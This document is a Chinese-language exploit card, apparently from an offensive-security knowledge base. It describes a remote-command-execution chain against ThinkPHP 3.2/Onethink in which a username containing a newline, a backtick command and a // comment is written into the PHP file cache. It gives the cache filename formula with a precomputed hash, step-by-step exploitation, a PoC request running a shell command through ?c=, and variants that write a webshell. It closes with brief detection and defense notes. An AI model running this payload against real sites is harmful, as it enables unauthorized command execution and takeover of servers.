---
id: web-php-framework-thinkphp32-nickname-list-s-cache-username-injection-backtick
title: ThinkPHP 3.2（Onethink）用户昵称列表 S() 缓存 getshell：用户名注入换行 + 反引号命令 + // 注释，缓存文件名 onethink_<md5(md5(key))>.php，访问 ?c=命令执行
type: scenario
domain: web
path: web/php/framework
technique: thinkphp32-nickname-list-s-cache-username-backtick-injection
tags:
- php
- thinkphp
- onethink
- cache
- getshell
- webshell
- newline-injection
- backtick
- web
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:40:43+08:00'
  notes: 已对照原文与图 13 核对：S('sys_user_nickname_list') 缓存点、用户名 payload %0a@`$_GET[c]`;//、图 13 filename($name)='onethink_'.md5(md5($name)) 与访问 Runtime/Temp/onethink_6d11f0be3af9c28d4120c8fd5fe65a40.php?c=cat /flag>/tmp/flag 均与原文一致，md5(md5('sys_user_nickname_list')) 已复算=6d11f0be3af9c28d4120c8fd5fe65a40。无版本号无 CVE，affected_versions 留空正确；domain=web 等于 path 第一段 web/php/framework；非 DoS、无『未打通』；卡内无赛事名/题目名/靶场域名/flag 原值。dedup_review 核对成立：同 sink 既有卡 web-php-framework-thinkphp32-fs-cache-php-webshell（通用 S()/F()、md5(name) 文件名）、thinkphp32-config-cache-admin-setting-webshell（DB_CONFIG_DATA 后台配置）、thinkcmf-sp-set-dynamic-config-authocode-s-cache-newline-php-rce（ThinkCMF sp_dynamic_config 未授权入口）、thinkphp50-cache-set-crlf-php-file-injection（TP5 CRLF）、thinkphp32-cache-option-template-cache-include-rce（模板缓存 include）逐张 show 确认存在且入口/文件名公式/payload 不同；dedup recommendation=new（related 5，无 duplicate/likely_duplicate）。
url: /docs/web/php/framework/web-php-framework-thinkphp32-nickname-list-s-cache-username-injection-backtick/
draft: false
kb_aliases:
- ThinkPHP 3.2 昵称列表缓存 getshell
- Onethink 缓存 getshell
- S() 缓存 用户名注入 反引号
- onethink_ md5(md5(name)) 缓存文件
- sys_user_nickname_list 缓存
---

## 一句话结论

基于 ThinkPHP 3.2 的 Onethink 把用户昵称列表用 `S('sys_user_nickname_list')` 缓存到 `Runtime/Temp/onethink_<md5(md5(key))>.php`；该文件把序列化数据放在 `//` 单行注释行里。若用户名可写入这段缓存且长度受限不大，提交以换行开头、带反引号命令与 `//` 尾注释的用户名（`%0a@`$_GET[c]`;//`），换行让 `@`$_GET[c]`;` 跳出注释成为可执行语句、`//` 又把尾部序列化数据注释掉；访问可 Web 访问的缓存文件并带 `?c=<命令>` 即执行命令。

## 原理

- **缓存 sink**：源码里 `if(empty($list)){ $list = S('sys_user_nickname_list'); }`——网站把用户昵称列表整段交给 `S()` 文件缓存。只要昵称（用户名）能被写入该缓存，值就进入缓存文件。
- **缓存文件格式**：ThinkPHP 3.2 的 S 文件缓存把序列化数据写进 `<?php` 后的 `//` 注释行，形如 `//000000000000a:1:{...s:N:"<值>";...}`；正常值里的 PHP 代码都会被注释吞掉。值以换行开头（`%0a`）并让换行后跟 PHP 语句，就能让语句落到注释行之外；值末尾的 `//` 把后续 `";}` 等残留序列化数据注释掉，保证文件语法合法。
- **payload**：用户名填 `%0a@`$_GET[c]`;//`（URL 解码后是 换行 + `@` + 反引号 `$_GET[c]` 反引号 + `;` + `//`）。`@` 抑制错误；PHP 中反引号是 shell 执行运算符，`$_GET[c]` 的值作为系统命令执行；`;//` 注释尾部。用户名有长度限制，这个 payload 很短。
- **缓存文件名公式**：Onethink 的缓存 `filename($name)` 为 `'onethink_' . md5(md5($name))`（原文源码截图）；对 `sys_user_nickname_list`，`md5(md5('sys_user_nickname_list'))` 即 `6d11f0be3af9c28d4120c8fd5fe65a40`，于是缓存路径为 `Runtime/Temp/onethink_6d11f0be3af9c28d4120c8fd5fe65a40.php`。
- **触发**：Runtime 在 Web 根下可直接访问；请求 `http://host:port/Runtime/Temp/onethink_<hash>.php?c=cat /flag>/tmp/flag`，缓存文件按 PHP 解析并执行反引号里的命令。
- **入口线索**：原文先发现站点备份文件 `www.zip`，下载审计源码得到 S() 缓存点、用户名长度限制与缓存文件名公式，再构造 payload。

## 触发条件

- 目标为 ThinkPHP 3.2 / Onethink 及同类 CMS，存在「用户昵称列表 → S() 缓存」这类把用户可控值写入缓存文件的逻辑。
- Runtime/Temp 位于 Web 可访问路径，服务器按 `.php` 解析。
- 用户名可注册/可修改且可进入缓存值；长度限制能被 `%0a@`$_GET[c]`;//` 这种短 payload 满足。
- 仅限授权测试。

## 利用步骤

1. 发现并下载备份文件（如 `www.zip`），审计源码找到 `S('sys_user_nickname_list')` 及 `'onethink_'.md5(md5($name))` 的缓存命名。
2. 计算缓存文件名：`onethink_` + `md5(md5('sys_user_nickname_list'))`。
3. 注册/修改用户名为 payload：`%0a@`$_GET[c]`;//`（URL 编码的换行 + 反引号命令 + `//` 注释）。
4. 触发昵称列表进入缓存（访问会调用 `S('sys_user_nickname_list')` 的页面，缓存为空时重新生成）。
5. 访问 `http://target/Runtime/Temp/onethink_<hash>.php?c=cat /flag>/tmp/flag`，命令执行。

## PoC

```text
用户名 payload（URL 编码）：
%0a@`$_GET[c]`;//

解码后：
<换行>@`$_GET[c]`;//

缓存文件（示意）：
<?php
//000000000000a:1:{...s:N:"<换行>@`$_GET[c]`;//";...}

访问：
GET /Runtime/Temp/onethink_6d11f0be3af9c28d4120c8fd5fe65a40.php?c=cat /flag>/tmp/flag HTTP/1.1
Host: target
```

## 变体与关联

- 关联：[[web-php-framework-thinkphp32-fs-cache-php-webshell]]（ThinkPHP 3.2 S()/F() 缓存值写 PHP 文件 getshell 的通用原理）、[[web-php-framework-thinkphp32-config-cache-admin-setting-webshell]]（后台配置项进 S('DB_CONFIG_DATA') 缓存的新行注入）、[[web-php-framework-thinkcmf-sp-set-dynamic-config-authocode-s-cache-newline-php-rce]]。
- 变体：语句可换 `phpinfo();//`；命令执行可换 `<?=` 写一句话等（受长度限制时优先反引号）；缓存 key 不同需按 md5(md5(key)) + 前缀重算文件名。
- 边界：Runtime 目录被 Web 拒绝访问、用户名做了字符白名单/去换行、缓存值经额外转义、或缓存文件不可直访且无包含点时该链不成立。

## 检测与防御

- 防御：对进入缓存/配置的用户输入做字符白名单与长度之外的过滤（禁止换行与控制字符）；缓存目录移出 Web 根或禁直接访问；S() 缓存改存非 `.php` 扩展名或加 `exit;` 头。
- 检测：用户名/昵称中出现换行、反引号、`$_GET`/`$_POST` 字样；访问 Runtime/Temp 下 `onethink_*.php` 的请求；Web 进程执行反引号命令（子进程异常）。
